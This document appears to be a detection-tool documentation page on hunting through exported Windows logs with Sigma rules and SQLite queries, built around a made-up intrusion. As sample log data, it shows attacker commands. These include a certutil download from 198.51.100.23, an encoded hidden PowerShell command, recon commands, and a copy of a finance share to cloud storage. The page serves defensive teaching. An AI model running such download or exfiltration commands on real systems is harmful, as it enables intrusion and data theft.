---
icon: sqlite
title: SQLite
description: Hunt through exported logs on a laptop with Sigma rules and plain SQL.
badges: ["incident response", "offline hunting"]
---

> [!TIP] Page summary
> - Load each log source into its own table named after its Sigma category, with every text column `COLLATE NOCASE`.
> - Point the backend at the tables with a ten-line pipeline.
> - Sweep SigmaHQ over the case, filter the management agent noise, then stack, first-seen and walk the tree by hand.
> - Move the queries that found something into Sigma rules for the SIEM.

On the first day of an incident you may have a ZIP of exported logs and no access to the client's SIEM. Load those logs into tables and search them locally with `sqlite3`, which ships with macOS and most Linux distributions.

The [SQLite backend](https://github.com/SigmaHQ/pySigma-backend-sqlite) turns each Sigma rule into a single `SELECT`. SQLite doesn't schedule searches or raise alerts, so keep continuous detection in your SIEM.

## The table comes first

Check the table name before running the converted query. The default `SELECT * FROM logs` assumes Zircolite's single wide table. For one conversion, use `-O table=process_creation`. To choose a table for each rule, follow the pipeline below as it sets the `table` state from the log source.

```sigma live targets="sqlite" [Whoami with /all]
title: Enumerate All Information With Whoami.EXE
logsource:
  category: process_creation
  product: windows
detection:
  selection_main_img:
    - Image|endswith: '\whoami.exe'
    - OriginalFileName: 'whoami.exe'
  selection_main_cli:
    CommandLine|contains|windash: ' -all'
  condition: all of selection_main_*
level: medium
```
```yaml pipeline focus="4-9"
name: hunt.db tables
priority: 100
transformations:
  - id: process_creation_table
    type: set_state
    key: table
    val: process_creation
    rule_conditions:
      - type: logsource
        category: process_creation
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
```
```json events
[
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami /all", "User": "CONTOSO\\m.okafor", "_expect": true, "_note": "Attacker on the jump host"},
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami  /all", "User": "CONTOSO\\a.patel-adm", "_expect": true, "_note": "Admin checking a token, a true match you still have to triage"},
  {"Image": "C:\\Windows\\System32\\whoami.exe", "OriginalFileName": "whoami.exe", "CommandLine": "whoami", "_expect": false, "_note": "Plain whoami is not the rule's concern"}
]
```

Sysmon and the Security log share almost no fields, so one combined table is mostly empty cells. A query fails to prepare when a column it names doesn't exist. Build each table from the event type's full field list.

## Building the case database

The [`examples/sqlite-hunt`](https://github.com/northsh/detection.studio/tree/main/examples/sqlite-hunt) folder holds a week of made-up telemetry from the contoso.local domain, 428 events from six workstations, a jump host and a file server, with an intrusion hidden in it. `build.py` reads `events.jsonl` and writes `hunt.db` with the two tables, `COLLATE NOCASE` on every text column and an index on the columns the hunts below group by.

```bash
cd examples/sqlite-hunt
python3 build.py
pip install sigma-cli pysigma-backend-sqlite==2.3.0
```

```text
process_creation: 335 rows
security: 93 rows
```

An equality such as `OriginalFileName='whoami.exe'` misses `WHOAMI.EXE` without `COLLATE NOCASE`. Convert with `-O collate_nocase=true` when you can't control the schema. The backend writes `contains`, `startswith` and `endswith` as `LIKE`, which ignores ASCII case.

Before investigating an empty result, check how much time the export covers. On a busy domain controller the Security log can roll over in hours. A file covering the last two hours won't help you rule out activity from earlier in the day.

```bash
sqlite3 -header -column hunt.db "SELECT 'process_creation' AS tbl, count(*) AS rows, min(timestamp) AS first, max(timestamp) AS last FROM process_creation UNION ALL SELECT 'security', count(*), min(timestamp), max(timestamp) FROM security"
```

```text
tbl               rows  first                     last
----------------  ----  ------------------------  ------------------------
process_creation  335   2026-11-02T01:14:00.000Z  2026-11-08T20:10:00.000Z
security          93    2026-11-02T07:34:03.000Z  2026-11-06T09:32:00.000Z
```

For real cases, [evtx_dump](https://github.com/omerbenamram/evtx) turns EVTX (Windows event log) files into JSON Lines with `-o jsonl --separate-json-attributes`, and adding `--recover-records` pulls back records still sitting in the free space of a cleared log. Flatten the `Event.EventData` keys and the same `build.py` loop loads them.

A JSON export needs no flattening if you load each record into a `doc` column and put a view per log source over it. The view pulls each field by path with `->>`. Give every view column `COLLATE NOCASE`. The `->>` result carries no collation.

```sql [views.sql]
CREATE TABLE raw (doc TEXT);
CREATE VIEW process_creation AS
SELECT doc->>'$.Event.EventData.Image'            COLLATE NOCASE AS Image,
       doc->>'$.Event.EventData.OriginalFileName' COLLATE NOCASE AS OriginalFileName,
       doc->>'$.Event.EventData.CommandLine'      COLLATE NOCASE AS CommandLine
FROM raw
WHERE doc->>'$.Event.System.EventID' = 1;
```

The converted `SELECT * FROM process_creation` runs against the view unchanged. A new field is one more line in the view.

## Sweeping SigmaHQ first

Run all of SigmaHQ's rules for the log sources you hold first. The `zircolite` output format writes every converted rule into one JSON file with its title and level. [`sweep.py`](https://github.com/northsh/detection.studio/blob/main/examples/sqlite-hunt/sweep.py) runs each query and prints the matches. It brings its own `regexp` function, as SQLite parses `REGEXP` but leaves the function to the application.

```bash
git clone --depth 1 https://github.com/SigmaHQ/sigma
sigma convert -t sqlite -f zircolite -p tables.yml -s sigma/rules/windows/process_creation/ > rules.json
python3 sweep.py rules.json
```

```text
high             1  PUA - Rclone Execution
high             1  PowerShell Base64 Encoded IEX Cmdlet
high             1  Suspicious Encoded PowerShell Command Line
high             1  Suspicious File Downloaded From Direct IP Via Certutil.EXE
high             1  Suspicious PowerShell Encoded Command Patterns
high             1  Suspicious Process Masquerading As SvcHost.EXE
high             1  System File Execution Location Anomaly
high             1  Uncommon Svchost Command Line Parameter
medium           1  Potential Recon Activity Via Nltest.EXE
medium           1  Suspicious Download Via Certutil.EXE
medium           1  Suspicious Execution of Powershell with Base64
medium           1  Uncommon Svchost Parent Process
medium           2  Enumerate All Information With Whoami.EXE
medium           2  Suspicious Group And Account Reconnaissance Activity Using Net.EXE
medium          56  Change PowerShell Policies to an Insecure Level
low              1  Nltest.EXE Execution
low              2  Local Accounts Discovery
low             57  Non Interactive PowerShell Process Spawned

1193 rules, 18 matched, 1 failed
  failed: Uncommon Child Process Of Conhost.EXE: no such column: Provider_Name
```

Start with the distribution of matches. Two rules account for 113 hits, a pattern consistent with a management agent. While you check that explanation, look at the rules that matched once or twice. Those bring you to certutil, an encoded PowerShell command and a copy of `svchost.exe` outside `System32`.

### Removing the agent noise

Before reading on, look at the two noisy rules and try to write the [filter](/docs/filtering) that removes them without hiding an attacker who also runs PowerShell with `-ExecutionPolicy Bypass`.

```bash
sqlite3 -header -column hunt.db "SELECT ParentImage, count(*) AS n, substr(min(CommandLine), instr(min(CommandLine), ' -') + 1, 64) AS args FROM process_creation WHERE Image LIKE '%\powershell.exe' GROUP BY ParentImage"
```

```text
ParentImage                  n   args
---------------------------  --  ----------------------------------------------------------------
C:\Windows\CCM\CcmExec.exe   56  -NoLogo -NonInteractive -ExecutionPolicy Bypass -File C:\Windows
C:\Windows\System32\cmd.exe  1   -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABO
```

> [!SUCCESS]- Show the answer
> The filter pins both the parent and the script folder, so an attacker driving the Configuration Manager client still alerts, and it applies only to the two rules by ID. The remaining hit on "Non Interactive PowerShell Process Spawned" is the attacker's encoded command.

```yaml [filters.yml]
title: Configuration Manager compliance scripts
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 87e3c4e8-a6a8-4ad9-bb4f-46e7ff99a180 # Change PowerShell Policies to an Insecure Level
    - f4bbd493-b796-416e-bbf2-121235348529 # Non Interactive PowerShell Process Spawned
  selection:
    ParentImage: 'C:\Windows\CCM\CcmExec.exe'
    CommandLine|contains: '\CCM\SystemTemp\'
  condition: not selection
```

```bash
sigma convert -t sqlite -f zircolite -p tables.yml --filter filters.yml -s sigma/rules/windows/process_creation/ > rules.json
python3 sweep.py rules.json | tail -4
```

```text
low              1  Non Interactive PowerShell Process Spawned
low              2  Local Accounts Discovery

1193 rules, 17 matched, 1 failed
```

### Sweeping the Security log

The `security` table gets the same treatment from SigmaHQ's `builtin/security` folder. The tables pipeline sends each of those rules to it.

```bash
sigma convert -t sqlite -f zircolite -p tables.yml -s sigma/rules/windows/builtin/security/ > security.json
python3 sweep.py security.json
```

```text
high             1  External Remote SMB Logon from Public IP
medium           1  External Remote RDP Logon from Public IP
medium          23  Failed Logon From Public IP

146 rules, 3 matched, 116 failed
  failed: AD Object WriteDAC Access: no such column: ObjectServer
  failed: Windows Defender Exclusion Registry Key - Write Access Requested: no such column: AccessList
  ...
```

The 116 failures are rules for event IDs this export doesn't hold, such as 4662, 4663 and 4648. Each names a part of the Security log the case is missing. The three hits all point at `203.0.113.45`, which sprayed 23 names and then logged on to the jump host twice. The [spray section](#spray-followed-by-a-success) below follows that address.

## Reading one rule's hits

To investigate a match, you'll usually want a smaller set of columns than the converted `SELECT *` gives you. Wrap the query in a subquery so you can choose what to display without editing the rule. Start with the two matches for [Enumerate All Information With Whoami.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml).

```bash
sigma convert -t sqlite -p tables.yml sigma/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml -o whoami.sql
sqlite3 -header -column hunt.db "SELECT timestamp, Computer, User, CommandLine FROM ($(cat whoami.sql))"
```

```text
timestamp                 Computer              User                 CommandLine
------------------------  --------------------  -------------------  ------------
2026-11-04T09:34:00.000Z  JUMP01.contoso.local  CONTOSO\a.patel-adm  whoami  /all
2026-11-06T01:57:09.114Z  JUMP01.contoso.local  CONTOSO\m.okafor     whoami /all
```

Follow `m.okafor`, who ran it at two in the morning. The other row is an administrator during working hours. Leave the administrator unfiltered, as one match a week is cheap to triage. Pass `-o` instead of redirecting standard output, so only SQL reaches the file.

## Stacking parent and child

Counting parent and child pairs by file name, rarest first, shows you what is rare in this network. The nested `replace` and `rtrim` take the file name from a Windows path, as SQLite has no basename function.

```sql [stack.sql]
SELECT lower(replace(ParentImage, rtrim(ParentImage, replace(ParentImage, '\', '')), '')) AS parent,
       lower(replace(Image, rtrim(Image, replace(Image, '\', '')), '')) AS child,
       count(*) AS events,
       count(DISTINCT Computer) AS hosts
FROM process_creation
GROUP BY parent, child
ORDER BY events, hosts
LIMIT 12;
```

```text
parent        child              events  hosts
------------  -----------------  ------  -----
chrome.exe    zoominstaller.exe  1       1
cmd.exe       certutil.exe       1       1
cmd.exe       nltest.exe         1       1
cmd.exe       powershell.exe     1       1
cmd.exe       svchost.exe        1       1
svchost.exe   rdpclip.exe        1       1
cmd.exe       whoami.exe         2       1
cmd.exe       net.exe            4       1
explorer.exe  cmd.exe            4       1
net.exe       net1.exe           4       1
code.exe      python.exe         5       1
explorer.exe  mmc.exe            5       1
```

A shell started `svchost.exe`, which the Service Control Manager should own ([masquerading](/docs/deeper/masquerading)), alongside certutil, nltest and PowerShell on one host. The Zoom installer and the Python run are the ordinary rare things that fill most of a real case. Stack by full path instead of file name when you hunt for [renamed binaries](/docs/deeper/renamed). Stack by `CommandLine` with the numbers stripped when you hunt for scripts.

## Finding first-seen activity

A first-seen query lists what appeared after a cut-off, with the events before 6 November as the [baseline](/docs/baselining#baselining-a-behaviour-rule).

```bash
sqlite3 -header -column hunt.db "SELECT Image, min(timestamp) AS first_seen, count(*) AS events, count(DISTINCT Computer) AS hosts FROM process_creation GROUP BY Image HAVING first_seen >= '2026-11-06' ORDER BY first_seen"
```

```text
Image                             first_seen                events  hosts
--------------------------------  ------------------------  ------  -----
C:\Windows\System32\rdpclip.exe   2026-11-06T01:55:19.114Z  1       1
C:\Windows\System32\nltest.exe    2026-11-06T01:58:19.114Z  1       1
C:\Windows\System32\certutil.exe  2026-11-06T02:03:43.114Z  1       1
C:\ProgramData\svchost.exe        2026-11-06T02:09:11.114Z  1       1
```

The same query over the Security table finds accounts signing in to new hosts, and grouping by logon type separates RDP (type 10) from a network logon to a share (type 3).

```bash
sqlite3 -header -column hunt.db "SELECT TargetUserName AS user, Computer, LogonType, min(timestamp) AS first_seen, count(*) AS logons FROM security WHERE EventID = 4624 GROUP BY user, Computer, LogonType HAVING first_seen >= '2026-11-06' ORDER BY first_seen"
```

```text
user      Computer              LogonType  first_seen                logons
--------  --------------------  ---------  ------------------------  ------
m.okafor  JUMP01.contoso.local  3          2026-11-06T01:54:56.114Z  1
m.okafor  JUMP01.contoso.local  10         2026-11-06T01:54:59.114Z  1
m.okafor  FS01.contoso.local    3          2026-11-06T02:09:12.114Z  1
```

`m.okafor` had not touched the jump host or the file server before. The file server logon arrives one second after the fake `svchost.exe` started copying `\\FS01\Finance`.

## Process tree from a recursive query

A recursive common table expression on `ProcessId` and `ParentProcessId` walks from the RDP session's `explorer.exe` down through each process it spawned. Ordering the recursion by depth, descending, makes SQLite go depth first.

```sql [tree.sql]
WITH RECURSIVE tree(pid, depth, ts, cmd) AS (
  SELECT ProcessId, 0, timestamp, CommandLine
  FROM process_creation
  WHERE Computer = 'JUMP01.contoso.local' AND User = 'CONTOSO\m.okafor'
    AND Image LIKE '%\explorer.exe'
  UNION ALL
  SELECT p.ProcessId, t.depth + 1, p.timestamp, p.CommandLine
  FROM process_creation p
  JOIN tree t ON p.ParentProcessId = t.pid
  WHERE p.Computer = 'JUMP01.contoso.local' AND p.timestamp >= t.ts
  ORDER BY 2 DESC
)
SELECT substr(ts, 12, 8) AS time,
       substr('        ', 1, depth * 2) || substr(cmd, 1, 60) AS process_tree
FROM tree;
```

```text
time      process_tree
--------  ----------------------------------------------------------------
01:55:21  C:\Windows\Explorer.EXE
01:56:30    "C:\Windows\system32\cmd.exe"
01:57:09      whoami /all
01:57:40      net group "Domain Admins" /domain
01:57:40        C:\Windows\system32\net1 group "Domain Admins" /domain
01:58:19      nltest /dclist:contoso.local
02:01:04      powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0AT
02:03:43      certutil.exe -urlcache -split -f http://198.51.100.23/rc.exe
02:09:11      C:\ProgramData\svchost.exe copy \\FS01\Finance mega:fin --tr
```

One `cmd.exe` session ran the whole chain, a hands-on-keyboard shape. Windows reuses process IDs, so the join also requires the same host and a child that started after its parent. On real Sysmon data, join on `ProcessGuid` and `ParentProcessGuid` instead, which are unique. This export leaves them empty.

## A timeline across tables

A `UNION ALL` over both tables, cut to the jump host and the half hour around the logon, adds what came before the RDP session. The Security half groups by event ID, logon type and address, so 23 failed logons read as one row.

```sql [timeline.sql]
SELECT substr(min(timestamp), 12, 8) AS time, 'security' AS source, count(*) AS n,
       EventID || ' type ' || LogonType || ' from ' || IpAddress AS event
FROM security
WHERE Computer = 'JUMP01.contoso.local'
  AND timestamp BETWEEN '2026-11-06T01:50' AND '2026-11-06T02:15'
GROUP BY EventID, LogonType, IpAddress
UNION ALL
SELECT substr(timestamp, 12, 8), 'process', 1, User || ' ' || substr(CommandLine, 1, 40)
FROM process_creation
WHERE Computer = 'JUMP01.contoso.local'
  AND timestamp BETWEEN '2026-11-06T01:50' AND '2026-11-06T02:15'
ORDER BY time;
```

```text
time      source    n   event
--------  --------  --  ---------------------------------------------------------
01:52:11  security  23  4625 type 3 from 203.0.113.45
01:54:56  security  1   4624 type 3 from 203.0.113.45
01:54:59  security  1   4624 type 10 from 203.0.113.45
01:55:19  process   1   CONTOSO\m.okafor rdpclip
01:55:21  process   1   CONTOSO\m.okafor C:\Windows\Explorer.EXE
01:56:30  process   1   CONTOSO\m.okafor "C:\Windows\system32\cmd.exe"
01:57:09  process   1   CONTOSO\m.okafor whoami /all
01:57:40  process   1   CONTOSO\m.okafor net group "Domain Admins" /domain
01:57:40  process   1   CONTOSO\m.okafor C:\Windows\system32\net1 group "Domain A
01:58:19  process   1   CONTOSO\m.okafor nltest /dclist:contoso.local
02:01:04  process   1   CONTOSO\m.okafor powershell.exe -nop -w hidden -enc SQBFA
02:03:43  process   1   CONTOSO\m.okafor certutil.exe -urlcache -split -f http://
02:09:11  process   1   CONTOSO\m.okafor C:\ProgramData\svchost.exe copy \\FS01\F
```

Putting the two tables in time order shows how quickly the incident developed. About three minutes separated the first failed logon from access to a desktop. Fourteen minutes later the attacker started copying the finance share.

## Spray followed by a success

Count failed logons per source address and join any later success from the same address to find a spray that worked. The query is hand-written. Loopback failures are console typos, so they stay out.

```sql [spray.sql]
WITH failures AS (
  SELECT IpAddress,
         count(*) AS failed,
         count(DISTINCT TargetUserName) AS users,
         sum(SubStatus = '0xc0000064') AS unknown_users,
         min(timestamp) AS first_failure
  FROM security
  WHERE EventID = 4625 AND IpAddress NOT IN ('127.0.0.1', '::1', '-')
  GROUP BY IpAddress
)
SELECT f.*, group_concat(DISTINCT s.TargetUserName) AS later_success
FROM failures f
LEFT JOIN security s
  ON s.EventID = 4624 AND s.IpAddress = f.IpAddress AND s.timestamp > f.first_failure
GROUP BY f.IpAddress
ORDER BY users DESC;
```

```text
IpAddress     failed  users  unknown_users  first_failure             later_success
------------  ------  -----  -------------  ------------------------  -------------
203.0.113.45  23      23     12             2026-11-06T01:52:11.066Z  m.okafor
```

The 24th name worked in this [password spray](/docs/deeper/spraying). The success is for an account that isn't among the failures. The 23 failures hit 23 different names, 12 of which don't exist (`0xc0000064`).

### Spray as a correlation rule

SQLite is the cheapest place to try a correlation threshold on your own logs. Backend 2.3.0 converts every correlation type into one SQL statement with window functions. This rule counts distinct user names per source address over ten minutes.

```sigma live targets="sqlite" [spray-correlation.yml]
title: Failed logon
name: failed_logon
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
  condition: selection
---
title: Password spray from one source
correlation:
  type: value_count
  rules:
    - failed_logon
  group-by:
    - IpAddress
  timespan: 10m
  condition:
    field: TargetUserName
    gte: 10
level: high
```
```yaml pipeline
name: hunt.db security table
priority: 100
transformations:
  - id: security_table
    type: set_state
    key: table
    val: security
    rule_conditions:
      - type: logsource
        service: security
```
```json replay
[
  {"note": "One address tries ten accounts in five minutes", "alert": true, "every": "30s", "events": [
    {"_times": 10, "EventID": 4625, "LogonType": 3, "TargetUserName": "user{n}", "IpAddress": "203.0.113.5"}
  ]},
  {"note": "One address tries the same account ten times", "alert": false, "every": "30s", "events": [
    {"_times": 10, "EventID": 4625, "LogonType": 3, "TargetUserName": "alice", "IpAddress": "203.0.113.5"}
  ]}
]
```

The generated SQL returns one row per window over the threshold, so group the output to get one alert per source. Save the rule as `spray-correlation.yml` and run it.

```bash
sigma convert -t sqlite -p tables.yml spray-correlation.yml -o spray.sql
sqlite3 -header -column hunt.db "SELECT group_keys, count(*) AS windows, datetime(min(window_end), 'unixepoch') AS first_alert, max(metric_value) AS max_users FROM ($(cat spray.sql)) GROUP BY group_keys"
```

```text
group_keys                    windows  first_alert          max_users
----------------------------  -------  -------------------  ---------
{"IpAddress":"203.0.113.45"}  14       2026-11-06 01:53:22  23
```

The count crossed the threshold 94 seconds before the successful logon. Compare that interval with the time it takes to collect the events, run the search and deliver an alert before you decide with the jump host team how to respond.

## Other offline tools

For SigmaHQ's verdict over a folder of EVTX files without the loading step, run one of these in parallel on the first day.

| Tool | Use it for |
|---|---|
| [Zircolite](https://github.com/wagga40/Zircolite) | The same backend over EVTX, JSON or a saved database. `--dbfile case.db` keeps the database so you can query it with the SQL above. |
| [Chainsaw](https://github.com/WithSecureLabs/chainsaw) | Fast keyword search and Sigma hunting across EVTX, with a mapping file such as `mappings/sigma-event-logs-all.yml`. |
| [Hayabusa](https://github.com/Yamato-Security/hayabusa) | A timeline of the incident, with noisy rules off by default. Add `--scan-all-evtx-files` for exports that merge channels. |

When the case is over, pick the queries you'd want to run again if another host showed the same behaviour. Write those as Sigma rules in the [Studio](/), keep examples from `events.jsonl` as test events and convert the rules for your SIEM.

## References

- [pySigma SQLite backend](https://github.com/SigmaHQ/pySigma-backend-sqlite)
- [SQLite: Datatypes and collation](https://www.sqlite.org/datatype3.html#collation)
- [SQLite: LIKE, GLOB and REGEXP](https://www.sqlite.org/lang_expr.html#like)
- [SQLite CLI](https://www.sqlite.org/cli.html)
- [SigmaHQ: Enumerate All Information With Whoami.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_whoami_all_execution.yml)
- [SigmaHQ: Rclone execution](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_pua_rclone_execution.yml)
- [Sigma meta filters](https://sigmahq.io/docs/meta/filters.html)
- [Sigma correlation rules](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-correlation-rules-specification.md)
- [evtx (evtx_dump)](https://github.com/omerbenamram/evtx)
- [Zircolite](https://github.com/wagga40/Zircolite)
- [Chainsaw](https://github.com/WithSecureLabs/chainsaw)
- [Hayabusa](https://github.com/Yamato-Security/hayabusa)
- [SANS ISC: Chainsaw, hunt, search, and extract event log records](https://isc.sans.edu/diary/29066)
- [WithSecure Labs: Chainsaw](https://labs.withsecure.com/tools/chainsaw)
